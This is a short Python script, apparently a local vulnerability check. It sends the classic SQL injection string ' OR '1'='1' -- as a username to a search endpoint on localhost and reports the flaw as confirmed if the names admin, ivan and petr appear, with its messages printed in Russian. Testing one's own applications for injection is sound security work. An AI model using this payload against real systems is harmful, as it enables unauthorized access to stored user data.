from urllib.request import urlopen
from urllib.parse import urlencode

def test_sql_injection():
    payload = "' OR '1'='1' -- "
    params = urlencode({"username": payload})
    url = f"http://127.0.0.1:8000/search?{params}"

    with urlopen(url) as response:
        page = response.read().decode("utf-8").lower()

    print("Ответ сервера:")
    print(page)

    vulnerable = all(
        name in page
        for name in ("admin", "ivan", "petr")
    )

    if vulnerable:
        print("\n[!] SQL Injection подтверждена.")
        return True

    print("\n[+] SQL Injection не обнаружена.")
    return False

if __name__ == "__main__":
    test_sql_injection()